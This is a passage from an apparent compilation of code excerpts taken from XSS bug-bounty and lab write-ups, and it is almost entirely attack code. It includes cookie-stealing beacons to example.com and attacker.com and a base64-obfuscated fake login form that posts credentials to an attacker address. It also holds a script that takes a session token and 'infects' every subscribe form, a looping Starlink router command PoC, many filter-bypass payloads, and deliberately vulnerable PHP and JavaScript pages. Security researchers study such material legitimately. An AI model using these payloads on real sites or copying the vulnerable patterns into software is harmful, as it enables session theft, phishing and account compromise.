 return !!await t.apiMethod(`delete:storage/file${n}`)
 // Only check: does e start with “/”? No traversal prevention.
}
```

## 153. 2 Self-XSS in 5 minutes
- Source: `telegram writeups (verbatim excerpts)`

```
<script>
    x=new XMLHttpRequest;
    x.onload=function(){
        document.write(this.responseText)
    };
    x.open("GET","file:///etc/passwd");
    x.send();
</script>
```

## 154. Discovery of Reflected XSS Vulnerability on a Global Car Website #2
- Source: `telegram writeups (verbatim excerpts)`

```
<script>
var img = new Image();
img.src = "http://example.com/steal?cookie=" + document.cookie;
</script>
```

## 155. Client-Side XSS: The DOM-based Debacle (Cross Site Scripting)
- Source: `telegram writeups (verbatim excerpts)`

```
<!DOCTYPE html>
<html>
<head>
    <title>Client-Side XSS Example</title>
    <script>
        document.addEventListener('DOMContentLoaded', function() {
            const params = new URLSearchParams(window.location.search);
            const name = params.get('name');
            if (name) {
                document.getElementById('greeting').innerHTML = 'Hello, ' + name;
            }
        });
    </script>
</head>
<body>
    <div id="greeting">Hello, Guest!</div>
</body>
</html>
```

## 156. Reflected XSS: Navigating the Web’s Wild West (Cross-Site Scripting)
- Source: `telegram writeups (verbatim excerpts)`

```
<html>
<head><title>Search</title></head>
<body>
    <h1>Search Results</h1>
    <p>You searched for: <?php echo $_GET['query']; ?></p>
</body>
</html>
```

## 157. 2023 Starlink Router Gen 2 XSS
- Source: `telegram writeups (verbatim excerpts)`

```
<html>
 <body>
  <h1>Proof of Concept</h1>
  <form id="PoC" method="POST" action="http://192.168.1.1/setup">
   <input type="hidden" name="ssid" value='" onfocus=javascript:alert(`XSS`); autofocus="'>
   <!-- <input type="hidden" name="password" value='" onfocus=javascript:alert(`XSS`); autofocus="'> -->
  </form>
  <script type="text/javascript">
   document.addEventListener("DOMContentLoaded", function() {
    document.getElementById("PoC").submit();
   });
  </script>
 </body>
<html>
```

## 158. 2023 Starlink Router Gen 2 XSS
- Source: `telegram writeups (verbatim excerpts)`

```
POST /SpaceX.API.Device.Device/Handle HTTP/1.1
Host: 192.168.100.1:9201
Content-Length: 8
x-grpc-web: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/117.0.5938.63 Safari/537.36
content-type: application/grpc-web+proto
Accept: */*
Origin: http://dishy.starlink.com
Referer: http://dishy.starlink.com/
Accept-Encoding: gzip, deflate, br
Accept-Language: ko-KR,ko;q=0.9,en-US;q=0.8,en;q=0.7
Connection: close
�}
```

## 159. 2023 Starlink Router Gen 2 XSS
- Source: `telegram writeups (verbatim excerpts)`

```
<html>
 <body>
  <h1>Dishy Stow and Unstow</h1>
  <form id="PoC" method="POST" action="http://192.168.100.1/setup">
   <!-- <input type="hidden" name="ssid" value='" onfocus=javascript:alert(`XSS`); autofocus="'> -->
   <input type="hidden" name="password" value='"><script>for(let i=0;i<100;i++){setTimeout(()=>{var xhr=new XMLHttpRequest();xhr.open("POST","http://192.168.100.1:9201/SpaceX.API.Device.Device/Handle",true);xhr.setRequestHeader("x-grpc-web","1");xhr.setRequestHeader("Content-Type","application/grpc-web+proto");xhr.onreadystatechange=()=>{if(xhr.readyState==4&&xhr.status==200){console.log(xhr.responseText);}};xhr.send(new Uint8Array([0,0,0,0,3,146,125,0]).buffer);setTimeout(()=>{var xhr2=new XMLHttpRequest();xhr2.open("POST","http://192.168.100.1:9201/SpaceX.API.Device.Device/Handle",true);xhr2.setRequestHeader("x-grpc-web","1");xhr2.setRequestHeader("Content-Type","application/grpc-web+proto");xhr2.onreadystatechange=()=>{if(xhr2.readyState==4&&xhr2.status==200){console.log(xhr2.responseText);}};xhr2.send(new Uint8Array([0,0,0,0,5,146,125,2,8,1]).buffer);},1000);},i*2000);}</script><input type="hidden'/>
  </form>
  <script type="text/javascript">
   document.addEventListener("DOMContentLoaded", function() {
    document.getElementById("PoC").submit();
   });
  </script>
 </body>
<html>
```

## 160. DOM-Based XSS for fun and profit $$$! | Bug Bounty POC
- Source: `telegram writeups (verbatim excerpts)`

```
function saveRegion(regionId, forceReload) {//Save selection
    customer_RegionId = regionId;
    $.ajax({
        type: 'POST',
        url: "/Unauthenticated/SaveRegion",
        data: {
            regionId: regionId
        },
        success: function (response) {
            setCookie('RegionId', regionId, 1);
            $('#select-region-modal').modal('hide');
            var url = getParameterByName('url');
            if (url != null && url != '') {
                createCookie('UAPathway', 'Start', 1);
                setTimeout(function () {
                    window.open(url, '_self');
                }, 1000);
```

## 161. DOM-Based XSS for fun and profit $$$! | Bug Bounty POC
- Source: `telegram writeups (verbatim excerpts)`

```
function getParameterByName(name, url = window.location.href) {
    name = name.replace(/[\[\]]/g, '\\$&');
    var regex = new RegExp('[?&]' + name + '(=([^&#]*)|&|#|$)'),
        results = regex.exec(url);
    if (!results) return null;
    if (!results[2]) return '';
    return decodeURIComponent(results[2].replace(/\+/g, ' '));
}
```

## 162. DOM-Based XSS for fun and profit $$$! | Bug Bounty POC
- Source: `telegram writeups (verbatim excerpts)`

```
javascript:alert(document.domain)
javascript:alert(document.cookie)
```

## 163. Winning QR with DOM-Based XSS | Bug Bounty POC
- Source: `telegram writeups (verbatim excerpts)`

```
function getParameterByName(name, url) {
    if (!url) url = window.location.href;
    name = name.replace(/[\[\]]/g, "\\$&");
    var regex = new RegExp("[?&]" + name + "(=([^&#]*)|&|#|$)"),
        results = regex.exec(url);
    if (!results) return null;
    if (!results[2]) return null;
    return decodeURIComponent(results[2].replace(/\+/g, " "))
```

## 164. Some XSS Situation 👾
- Source: `telegram writeups (verbatim excerpts)`

```
<body>
    <h1>Feedback Form</h1>
    <div class="feedback-box">
        <form method="get" action="">
            <label for="feedback">Leave your feedback:</label><br>
            <textarea id="feedback" name="feedback" placeholder="Enter your feedback here..."></textarea><br>
            <button type="submit">Submit Feedback</button>
        </form>
    </div>
    <?php
    // XSS vulnerability: Data coming from the user is printed directly to the screen.
    if (isset($_GET['feedback'])) {
        $feedback = $_GET['feedback'];
        echo "<div class='result'><p>Your feedback: " . $feedback . "</p></div>";  // Reflected XSS açığı
    }
    ?>
</body>
</html>
PAYLOAD ->> <script>alert('THERE IS A XSS')</script>
```

## 165. Some XSS Situation 👾
- Source: `telegram writeups (verbatim excerpts)`

```
<body>
    <h1>Leave a Comment</h1>
    <div class="form-container">
        <form method="POST" action="">
            <label for="name">Your Name:</label>
            <input type="text" id="name" name="name" placeholder="Enter your name">
            <label for="comment">Your Comment:</label>
            <textarea id="comment" name="comment" placeholder="Write your comment"></textarea>
            <button type="submit">Submit</button>
        </form>
    </div>
    <?php
      if ($_SERVER['REQUEST_METHOD'] === 'POST') {
          $name = $_POST['name'];
          $comment = $_POST['comment'];
  
         // XSS vulnerability: Data coming from the user is printed directly to the screen.
          echo "<div class='result'>";
          echo "<p><strong>$name</strong> commented: </p>";
          echo "<p>$comment</p>";
          echo "</div>";
      }
    ?>
</body>
</html>
PAYLOAD ->> <script>alert('THERE IS A XSS')</script>
```

## 166. Some XSS Situation 👾
- Source: `telegram writeups (verbatim excerpts)`

```
<body>
    <h1>Custom Header Example</h1>
    
    <?php
    if (isset($_SERVER['HTTP_CUSTOM_HEADER'])) {
        $customHeader = $_SERVER['HTTP_CUSTOM_HEADER'];
        echo "<p>You sent a custom header: " . $customHeader . "</p>";
    }
    ?>
</body>
</html>
PAYLOAD ->>  <script>alert('xss');</script>
In this example, the exploit was performed using burpsuite and replacing
the referer content in the request with the payload.
```

## 167. Some XSS Situation 👾
- Source: `telegram writeups (verbatim excerpts)`

```
<body>
    <h1>Leave a comment</h1>
    <!-- Comment Form -->
    <form action="stored_post.php" method="POST">
        <label for="comment">Your Comment:</label>
        <textarea id="comment" name="comment"></textarea>
        <input type="submit" value="Submit">
    </form>
    <?php
    // File to store comments
    $file = 'comments.txt';
    // Check if a comment is submitted
    if ($_SERVER["REQUEST_METHOD"] == "POST" && !empty($_POST['comment'])) {
        $comment = $_POST['comment'];
        // Save comment to the file
        file_put_contents($file, $comment . PHP_EOL, FILE_APPEND);
        echo "<p>Comment saved!</p>";
    }
    // Display stored comments
    if (file_exists($file)) {
        echo "<h2>Comments:</h2>";
        $comments = file($file, FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES);
        foreach ($comments as $comment) {
            // Display the comment directly (XSS vulnerability here if unsanitized)
            echo "<p>" . $comment . "</p>";
        }
    }
    ?>
</body>
</html>
```

## 168. Some XSS Situation 👾
- Source: `telegram writeups (verbatim excerpts)`

```
<body>
    <h1>Update your bio</h1>
    <!-- Form to update bio -->
    <form action="stored_get.php" method="GET">
        <label for="bio">Update your bio:</label>
        <textarea id="bio" name="bio"></textarea>
        <input type="submit" value="Update">
    </form>
    <?php
    // Check if a bio is submitted via GET
    if (isset($_GET['bio'])) {
        $bio = $_GET['bio'];
        // Save the bio to a file (could be database)
        file_put_contents('bio.txt', $bio . PHP_EOL);
        // Display the bio directly (vulnerable to XSS)
        echo "<div class='bio'><h2>Your Bio:</h2><p>" . $bio . "</p></div>";
    }
    ?>
</body>
</html>
```

## 169. Some XSS Situation 👾
- Source: `telegram writeups (verbatim excerpts)`

```
<body>
    <h1>Leave a Review</h1>
    <!-- Review Form -->
    <form action="stored_header.php" method="POST">
        <label for="review">Leave a review:</label>
        <textarea id="review" name="review"></textarea>
        <input type="submit" value="Submit">
    </form>
    <?php
    // Check if the review is submitted via POST form
    if ($_SERVER["REQUEST_METHOD"] == "POST" && isset($_POST['review'])) {
        $review = $_POST['review'];
        // Store the review in a file (vulnerable to XSS)
        file_put_contents('reviews.txt', $review . PHP_EOL, FILE_APPEND);
        echo "<p>Review submitted!</p>";
    }
    // Capture the review from a custom header ('X-Review')
    if (isset($_SERVER['HTTP_X_REVIEW'])) {
        $headerReview = $_SERVER['HTTP_X_REVIEW'];
        // Store the header review in a file
        file_put_contents('reviews.txt', $headerReview . PHP_EOL, FILE_APPEND);
        echo "<p>Review submitted via header!</p>";
    }
    // Display stored reviews
    if (file_exists('reviews.txt')) {
        echo "<div class='reviews'><h2>Stored Reviews:</h2>";
        $reviews = file('reviews.txt', FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES);
        foreach ($reviews as $storedReview) {
            // Display the reviews directly (unsanitized, XSS vulnerability here)
            echo "<p>" . $storedReview . "</p>";
        }
        echo "</div>";
    }
    ?>
</body>
</html>
```

## 170. Some XSS Situation 👾
- Source: `telegram writeups (verbatim excerpts)`

```
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>DOM XSS Using GET</title>
    <style>
        body {
            font-family: Arial, sans-serif;
            background-color: #000; /* Black background */
            color: #E0E0E0; /* Soft gray text */
            text-align: center;
            padding: 50px;
        }
        h1 {
            color: #B2DFDB; /* Soft teal heading */
        }
    </style>
</head>
<body>
    <h1>DOM XSS Using GET Method</h1>
    <p id="output"></p>
    <script>
        var query = document.location.search;
        document.getElementById("output").innerHTML = "You searched for: " + query;
    </script>
</body>
</html>
```

## 171. Some XSS Situation 👾
- Source: `telegram writeups (verbatim excerpts)`

```
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>DOM XSS Using POST</title>
    <style>
        body {
            font-family: Arial, sans-serif;
            background-color: #000; /* Black background */
            color: #E0E0E0; /* Soft gray text */
            text-align: center;
            padding: 50px;
        }
        h1 {
            color: #B2DFDB; /* Soft teal heading */
        }
        textarea {
            width: 300px;
            height: 100px;
            background-color: #444; /* Darker area for input */
            color: #E0E0E0; /* Soft gray text */
            border: 1px solid #B2DFDB; /* Soft teal border */
            border-radius: 5px;
            padding: 5px;
        }
    </style>
</head>
<body>
    <h1>DOM XSS Using POST Method</h1>
    <form action="" method="POST">
        <label for="comment">Leave a comment:</label><br>
        <textarea id="comment" name="comment"></textarea><br>
        <input type="submit" value="Submit">
    </form>
    <div id="display"></div>
    <?php
    // Check for POST submission
    if ($_SERVER["REQUEST_METHOD"] == "POST" && isset($_POST['comment'])) {
        $comment = $_POST['comment'];
        // Display the comment directly (XSS vulnerability)
        echo "<script>document.getElementById('display').innerHTML = 'User input: " . $comment . "';</script>";
    }
    ?>
</body>
</html>
```

## 172. 5 Real World XSS Bypasses I Discovered in 2026
- Source: `telegram writeups (verbatim excerpts)`

```
<head>
    <meta name="viewport" content="<img src=1 onerror=alert(`xss`)>">
</head>
```

## 173. How I Found a Reflected XSS Bug in 45 Minutes Using ChatGPT — and Earned $800
- Source: `telegram writeups (verbatim excerpts)`

```
<script>
  window.searchQuery = "meeting report";
</script>
```

## 174. How I Found a Reflected XSS Bug in 45 Minutes Using ChatGPT — and Earned $800
- Source: `telegram writeups (verbatim excerpts)`

```
<script>
  window.searchQuery = "";alert(1);//";
</script>
```

## 175. How a Simple Google Dork Led Me to Find Reflected XSS & HTML Injection on NASA and Earn a Letter of Recognition \[April 2026\]
- Source: `telegram writeups (verbatim excerpts)`

```
XSS Payload: ItsS4LEH"><img src=x onerror=alert(document.cookie)><div style="
FULL URL: https://[REDACTED].nasa.gov/[REDACTED]?param1=p1¶m2=p2¶m3=p3&popup_flag=ItsS4LEH"><img src=x onerror=alert(document.cookie)><div style="
```

## 176. How a Simple Google Dork Led Me to Find Reflected XSS & HTML Injection on NASA and Earn a Letter of Recognition \[April 2026\]
- Source: `telegram writeups (verbatim excerpts)`

```
HTML Injection Payload: ItsS4LEH"><h3><a href="https://example.com/">Click Here to Re-Authenticate.</a></h3><div style="
FULL URL: https://[REDACTED].nasa.gov/[REDACTED]?param1=p1¶m2=p2¶m3=p3&popup_flag=ItsS4LEH"><h3><a href="https://example.com/">Click Here to Re-Authenticate.</a></h3><div style="
```

## 177. How I found my first Reflected XSS
- Source: `telegram writeups (verbatim excerpts)`

```
<script> 
  var queryString = {"data":"data", "data2":"data2", "name":"<script>alert(1) 
</script>
```

## 178. Hello to all you curious hackers. It’s been two weeks since I discovered this vulnerability, and ever since, I’ve been planning to write about it. Yesterday, one of my friends wrote his first write-up, which motivated me
- Source: `telegram writeups (verbatim excerpts)`

```
PUT /subscribe-form/{form-id}
Host: api.target.com
Authorization: bearer {token}
..
..
..
{"html":"<div class\"...\"> </div> "}
```

## 179. Hello to all you curious hackers. It’s been two weeks since I discovered this vulnerability, and ever since, I’ve been planning to write about it. Yesterday, one of my friends wrote his first write-up, which motivated me
- Source: `telegram writeups (verbatim excerpts)`

```
function get_list_ids(token){
var xhr = new XMLHttpRequest();
// Define the URL with query parameters
var url = 'https://api.target.com/subscribe-form?limit=100&offset=0&searchName=&orderBy=createdAt&orderType=desc';
// Open a GET request to the URL
xhr.open('GET', url, true);
// Set the authorization header
xhr.setRequestHeader('Authorization', 'Bearer '+token);
// Set up an event handler for when the request is complete
xhr.onreadystatechange = function() {
  if (xhr.readyState === 4) {
    if (xhr.status >= 200 && xhr.status < 300) {
      // Parse the JSON response
      var responseText = xhr.responseText;
      var jsonResponse = JSON.parse(responseText);
      // Access the "list" array in the JSON response
      var listArray = jsonResponse.result.list;
      // Extract the list IDs into an array
      var listIds = listArray.map(function(item) {
        return item.id;
      });
      // Output the list IDs as an array
      listIds.forEach(function(id) {
  infect_the_form(id,token);
});;
    } else {
      // Handle error here
      console.error('XHR request failed with status:', xhr.status);
    }
  }
};
// Send the XHR request
xhr.send();
}
//document.write("<h1>Loading, please wait... !</h1>");
var xhr = new XMLHttpRequest();
xhr.open('GET', 'https://target.com/en/v5/', true);
xhr.withCredentials = true;
xhr.onreadystatechange = function() {
  if (xhr.readyState === 4) {
    if (xhr.status >= 200 && xhr.status < 300) {
      // You can also access all headers as a string
   var auth_cookie = xhr.getResponseHeader('x-session-id')
      var token = xhr.responseText.match(/<script>window\.globalAgAccessToken = "(.*)";<\/script>/)[1];
   get_list_ids(token);
// Other response handling code goes here
    } else {
      // Handle error here
      console.error('XHR request failed with status:', xhr.status);
    }
  }
};
xhr.send();
```

## 180. Hello to all you curious hackers. It’s been two weeks since I discovered this vulnerability, and ever since, I’ve been planning to write about it. Yesterday, one of my friends wrote his first write-up, which motivated me
- Source: `telegram writeups (verbatim excerpts)`

```
function infect_the_form(id,token){
var xhr = new XMLHttpRequest();
// Define the URL
var url = 'https://api.target.com/subscribe-form/' + id;
// Open a PUT request to the URL
xhr.open('PUT', url, true);
// Set the authorization header
xhr.setRequestHeader('Authorization', 'Bearer '+token);
// Set the Content-Type header to specify JSON data
xhr.setRequestHeader('Content-Type', 'application/json');
var jsonData = {"html":"MY_EXPLOIT_IS_HERE"};
// Convert the JSON data to a string
var jsonDataString = JSON.stringify(jsonData);
// Set up an event handler for when the request is complete
xhr.onreadystatechange = function() {
  if (xhr.readyState === 4) {
    if (xhr.status >= 200 && xhr.status < 300) {
      // Request was successful
      alert('form '+id+' infected');
    } else {
      // Handle error here
      console.error('XHR request failed with status:', xhr.status);
    }
  }
};
// Send the XHR request with the JSON data in the body
xhr.send(jsonDataString);
}
```

## 181. How I was able to steal users credentials via Swagger UI DOM-XSS
- Source: `telegram writeups (verbatim excerpts)`

```
swagger: '2.0'
info:
  title: XSS Attack BY M0X0101
  description: |
    <form><math><mtext></form><form><mglyph><svg><mtext><textarea><path id="</textarea><img onerror=alert(document.cookie) src=1>"></form>
  version: production
basePath: /JSSResource/
produces:
  - application/xml
  - application/json
consumes:
  - application/xml
  - application/json
security:
  - basicAuth: []
paths:
  /M0X0101:
    get:
      responses:
        '200':
          description: No response was specified
      tags:
        - M0X0101_XSS_D
      operationId: findAccounts
      summary: Finds all accounts
  '/hack/hachid/{id}':
    delete:
      parameters:
        - description: |
            <form><math><mtext></form><form><mglyph><svg><mtext><textarea><path id="</textarea><img onerror=alert(document.cookie) src=1>"></form>
          format: int64
          in: path
          name: id
          required: true
          type: integer
      responses:
        '200':
          description: No response was specified
```

## 182. How I was able to steal users credentials via Swagger UI DOM-XSS
- Source: `telegram writeups (verbatim excerpts)`

```
swagger: '2.0'
info:
  title: XSS Attack BY M0X0101
  description: |
    <form><math><mtext></form><form><mglyph><svg><mtext><textarea><path id="</textarea><img src=x id='ZG9jdW1lbnQuYm9keS5pbm5lckhUTUw9Jyc7IHZhciBhPWRvY3VtZW50LmNyZWF0ZUVsZW1lbnQoJ2Zvcm0nKTthLmFjdGlvbj0iaHR0cDovL0lQOlBPUlQiO2EubWV0aG9kPSdQT1NUJzthLmlubmVySFRNTD0nPGNlbnRlcj5Vc2VybmFtZTogPGlucHV0IHR5cGU9InRleHQiIG5hbWU9InVzZXJOYW1lIj48YnI+UGFzc3dvcmQ6IDxpbnB1dCB0eXBlPSJwYXNzd29yZCIgbmFtZT0icHdkIj48YnI+PGlucHV0IHR5cGU9InN1Ym1pdCIgdmFsdWU9IkxvZ2luIj48L2NlbnRlcj4nOyBkb2N1bWVudC5ib2R5LmFwcGVuZENoaWxkKGEpOw==' onerror='eval(atob(this.id))'>"></form>
  version: production
basePath: /JSSResource/
produces:
  - application/xml
  - application/json
consumes:
  - application/xml
  - application/json
security:
  - basicAuth: []
paths:
  /M0X0101:
    get:
      responses:
        '200':
          description: No response was specified
      tags:
        - M0X0101_XSS_D
      operationId: findAccounts
      summary: Finds all accounts
  '/hack/hachid/{id}':
    delete:
      parameters:
        - description: |
            <form><math><mtext></form><form><mglyph><svg><mtext><textarea><path id="</textarea><img src=x id='ZG9jdW1lbnQuYm9keS5pbm5lckhUTUw9Jyc7IHZhciBhPWRvY3VtZW50LmNyZWF0ZUVsZW1lbnQoJ2Zvcm0nKTthLmFjdGlvbj0iaHR0cDovL0lQOlBPUlQiO2EubWV0aG9kPSdQT1NUJzthLmlubmVySFRNTD0nPGNlbnRlcj5Vc2VybmFtZTogPGlucHV0IHR5cGU9InRleHQiIG5hbWU9InVzZXJOYW1lIj48YnI+UGFzc3dvcmQ6IDxpbnB1dCB0eXBlPSJwYXNzd29yZCIgbmFtZT0icHdkIj48YnI+PGlucHV0IHR5cGU9InN1Ym1pdCIgdmFsdWU9IkxvZ2luIj48L2NlbnRlcj4nOyBkb2N1bWVudC5ib2R5LmFwcGVuZENoaWxkKGEpOw==' onerror='eval(atob(this.id))'>"></form>
          format: int64
          in: path
          name: id
          required: true
          type: integer
      responses:
        '200':
          description: No response was specified
```

## 183. Reflected XSS into a JavaScript string with angle brackets HTML encoded
- Source: `telegram writeups (verbatim excerpts)`

```
<!-- M4rdukWasH3re -->
<section class="blog-header">
    <h1>0 search results for 'M4rdukWasH3re'</h1>
    <hr>
</section>
<script>
    var searchTerms = 'M4rdukWasH3re';
    document.write('<img src="/resources/images/tracker.gif?searchTerms='+encodeURIComponent(searchTerms)+'">');
</script>
<img src="/resources/images/tracker.gif?searchTerms=M4rdukWasH3re">
```

## 184. Reflected XSS into a JavaScript string with angle brackets HTML encoded
- Source: `telegram writeups (verbatim excerpts)`

```
<!-- M4rdukWasH3re' -->
<section class="blog-header">
    <h1>0 search results for 'M4rdukWasH3re''</h1>
    <hr>
</section>
<script>
    var searchTerms = 'M4rdukWasH3re'';
    document.write('<img src="/resources/images/tracker.gif?searchTerms='+encodeURIComponent(searchTerms)+'">');
</script>
```

## 185. Reflected XSS into a JavaScript string with angle brackets HTML encoded
- Source: `telegram writeups (verbatim excerpts)`

```
<!-- M4rdukWasH3re' + alert(1) + ' -->
<section class="blog-header">
    <h1>0 search results for 'M4rdukWasH3re' + alert(1) + ''</h1>
    <hr>
</section>
<script>
    var searchTerms = 'M4rdukWasH3re' + alert(1) + '';
    document.write('<img src="/resources/images/tracker.gif?searchTerms='+encodeURIComponent(searchTerms)+'">');
</script>
<img src="/resources/images/tracker.gif?searchTerms=M4rdukWasH3reundefined">
```

## 186. Reflected XSS into a JavaScript String with Single Quote and Backslash Escaped
- Source: `telegram writeups (verbatim excerpts)`

```
<!-- We are interested in this one in the <script> tag -->
<script>
    var searchTerms = 'M4rdukWasH3re';
    document.write('<img src="/resources/images/tracker.gif?searchTerms='+encodeURIComponent(searchTerms)+'">');
</script>
```

## 187. Reflected XSS into a JavaScript String with Single Quote and Backslash Escaped
- Source: `telegram writeups (verbatim excerpts)`

```
<!-- DOM result after searching for M4rdukWasH3re' -->
<script>
    var searchTerms = 'M4rdukWasH3re\'';
    document.write('<img src="/resources/images/tracker.gif?searchTerms='+encodeURIComponent(searchTerms)+'">');
</script>
```

## 188. Reflected XSS into a JavaScript String with Single Quote and Backslash Escaped
- Source: `telegram writeups (verbatim excerpts)`

```
<!-- DOM results after searchinf for M4rdukWasH3re\' -->
<script>
    var searchTerms = 'M4rdukWasH3re\\\'';
    document.write('<img src="/resources/images/tracker.gif?searchTerms='+encodeURIComponent(searchTerms)+'">');
</script>
```

## 189. Reflected XSS into a JavaScript String with Single Quote and Backslash Escaped
- Source: `telegram writeups (verbatim excerpts)`

```
<!-- Payload -->
</script><script>alert(1)</script>
```

## 190. Reflected XSS into a Template Literal with Angle Brackets, Single, Double Quotes, Backslash, and Backticks Unicode-Escaped
- Source: `telegram writeups (verbatim excerpts)`

```
// Example:
const name = "Marduk";
const age = 2200;
const message = `Hello, my name is ${name} and I am ${age} years old.`;
console.log(message);
// Output: Hello, my name is Marduk and I am 2200 years old.
```

## 191. Reflected XSS into a Template Literal with Angle Brackets, Single, Double Quotes, Backslash, and Backticks Unicode-Escaped
- Source: `telegram writeups (verbatim excerpts)`

```
<!-- DOM-browser -->
<section class="blog-header">
    <h1 id="searchMessage">0 search results for 'M4rdukwasH3re'</h1>
    <script>
        var message = `0 search results for 'M4rdukwasH3re'`;
        document.getElementById('searchMessage').innerText = message;
    </script>
    <hr>
</section>
```

## 192. Reflected XSS into a Template Literal with Angle Brackets, Single, Double Quotes, Backslash, and Backticks Unicode-Escaped
- Source: `telegram writeups (verbatim excerpts)`

```
// Final payload
${alert(1)}
```

## 193. Reflected XSS into a Template Literal with Angle Brackets, Single, Double Quotes, Backslash, and Backticks Unicode-Escaped
- Source: `telegram writeups (verbatim excerpts)`

```
<!-- DOM-browser. Notice our alert() is valid JavaScript! -->
<section class="blog-header">
    <h1 id="searchMessage">0 search results for 'undefined'</h1>
    <script>
        var message = `0 search results for '${alert(1)}'`;
        document.getElementById('searchMessage').innerText = message;
    </script>
    <hr>
</section>
```

## 194. Reflected XSS into attribute with angle brackets HTML-encoded
- Source: `telegram writeups (verbatim excerpts)`

```
<!-- Previous script -->
<script>alert(document.cookie)</script>
<!-- Used to "Break out" of -->
<h1>0 search results for 'M4rdukWasH3re'</h1>
```

## 195. Reflected XSS into HTML context with all tags blocked except custom ones
- Source: `telegram writeups (verbatim excerpts)`

```
// Replace 'YOUR-LAB-ID' with your lab id from your URL 
https://YOUR-LAB-ID.web-security-academy.net/?search=<my-tag+onfocus%3D'alert(document.cookie)'+id%3D'x'+tabindex%3D'1'>#x
```

## 196. Reflected XSS with some SVG markup allowed
- Source: `telegram writeups (verbatim excerpts)`

```
<!-- Our simple XSS payload -->
<img src=0 onerror=alert(1)>
```

## 197. Reflected XSS with some SVG markup allowed
- Source: `telegram writeups (verbatim excerpts)`

```
<!-- Change GET request from: -->
GET /?search=<§§> HTTP/1.1
<!-- To the following: -->
GET /?search=<svg><animateTransform%20§§=1> HTTP/1.1
```

## 198. XSS Explained: A Complete Guide to Cross-Site Scripting with Practical Examples
- Source: `telegram writeups (verbatim excerpts)`

```
<div class="comment">
    <p>User123: <script>alert('XSS Attack');</script></p>
</div>
```

## 199. XSS Explained: A Complete Guide to Cross-Site Scripting with Practical Examples
- Source: `telegram writeups (verbatim excerpts)`

```
function changeText() {
    document.getElementById('greeting').innerText = 'Hello, XSS';
}
```

## 200. Member-only story
- Source: `telegram writeups (verbatim excerpts)`

```
<script>
document.body.addEventListener('click', () => 
    setTimeout(() => 
        new Audio('https://www.myinstants.com/media/sounds/among-us-role-reveal-sound.mp3').play(), 2000), 
    { once: true });
</script>
```

## 201. XSS CHECKLIST
- Source: `telegram writeups (verbatim excerpts)`

```
<html>
  <body>
    <p>Aradığınız kelime: <b>{{user_input}}</b></p>
  </body>
</html>
```

## 202. XSS CHECKLIST
- Source: `telegram writeups (verbatim excerpts)`

```
<html>
  <body>
    <p>Aradığınız kelime: <b><script>alert(1)</script></b></p>
  </body>
</html>
```

## 203. XSS CHECKLIST
- Source: `telegram writeups (verbatim excerpts)`

```
<html>
  <body>
    <input type="text" name="input" value="{{user_input}}">
  </body>
</html>
```

## 204. XSS CHECKLIST
- Source: `telegram writeups (verbatim excerpts)`

```
<html>
  <body>
    <input type="text" name="input" value=""><script>alert(1)</script>">
  </body>
</html>
```

## 205. XSS CHECKLIST
- Source: `telegram writeups (verbatim excerpts)`

```
<html>
  <body>
    <input type="text" name="input" value='{{user_input}}'>
  </body>
</html>
```

## 206. XSS CHECKLIST
- Source: `telegram writeups (verbatim excerpts)`

```
<html>
  <body>
    <input type="text" name="input" value=' '><script>alert(1)</script>'>
  </body>
</html>
```

## 207. XSS CHECKLIST
- Source: `telegram writeups (verbatim excerpts)`

```
<html>
  <body>
    <input type="text" name="input" value={{user_input}}>
  </body>
</html>
```

## 208. XSS CHECKLIST
- Source: `telegram writeups (verbatim excerpts)`

```
<html>
  <body>
    <input type="text" name="input" value=><script>alert(1)</script>>
  </body>
</html>
```

## 209. XSS CHECKLIST
- Source: `telegram writeups (verbatim excerpts)`

```
<html>
  <body>
    <script src="{{userinput}}"></script>
  </body>
</html>
```

## 210. XSS CHECKLIST
- Source: `telegram writeups (verbatim excerpts)`

```
<html>
  <body>
    <script src="http://attacker.com/evil.js"></script>
  </body>
</html>
```

## 211. XSS CHECKLIST
- Source: `telegram writeups (verbatim excerpts)`

```
<html>
  <body>
    <a href="{{userinput}}">Click here</a>
  </body>
</html>
```

## 212. XSS CHECKLIST
- Source: `telegram writeups (verbatim excerpts)`

```
<html>
  <body>
    <a href="javascript:alert(1)//">Click here</a>
  </body>
</html>
```

## 213. XSS CHECKLIST
- Source: `telegram writeups (verbatim excerpts)`

```
<html>
  <body>
    <script>
      var welcomeMessage = "Hoşgeldiniz, {{user_input}}!";
      document.write(welcomeMessage);
    </script>
  </body>
</html>
```

## 214. XSS CHECKLIST
- Source: `telegram writeups (verbatim excerpts)`

```
<html>
  <body>
    <script>
      var welcomeMessage = "Hoşgeldiniz, "; alert(1); //!";
      document.write(welcomeMessage);
    </script>
  </body>
</html>
```

## 215. XSS CHECKLIST
- Source: `telegram writeups (verbatim excerpts)`

```
function doSearchQuery(query) {
    document.getElementById('searchMessage').innerHTML = query;
}
var query = (new URLSearchParams(window.location.search)).get('search');
if(query) {
    doSearchQuery(query);
}
```

## 216. XSS CHECKLIST
- Source: `telegram writeups (verbatim excerpts)`

```
function doSearchQuery(query) {
    document.getElementById('searchMessage').innerHTML = query;
}
```

## 217. XSS Discovery: How Hackers Actually Find Cross-Site Scripting Vulnerabilities
- Source: `telegram writeups (verbatim excerpts)`

```
[!] Testing parameter: task
[!] Reflections found: 1
[~] Generating payloads
[!] Payloads generated: 3072
```

## 218. Finding and Reporting an XSS Vulnerability: My Bug Bounty Journey
- Source: `telegram writeups (verbatim excerpts)`

```
Initial URL:
The original URL for the search functionality on the website is as follows:
https://www.vulnerable.com/search/products/MICK19J/filter/*/
-
Modification of the URL:
To test for vulnerabilities,
I removed the unnecessary /filter/*/ part of the URL, leaving the following:
https://www.vulnerable.com/search/products/MICK19J
-
Injecting the Payload:
Next,
I crafted an XSS payload to test if the website properly sanitized user input.
The payload I injected was:
https://www.vulnerable.com/search/products/MICK19J"><svg onload=alert('XSS')>
-
What Happens Upon Injection:
The URL changes the href attribute to the following:
<a href="/search/products/MICK19J">
The injected XSS payload "<svg onload=alert('XSS')>" is added, 
altering the href to:
<a href="/search/products/MICK19J"><svg onload=alert('XSS')>
This successfully executes the JavaScript payload,
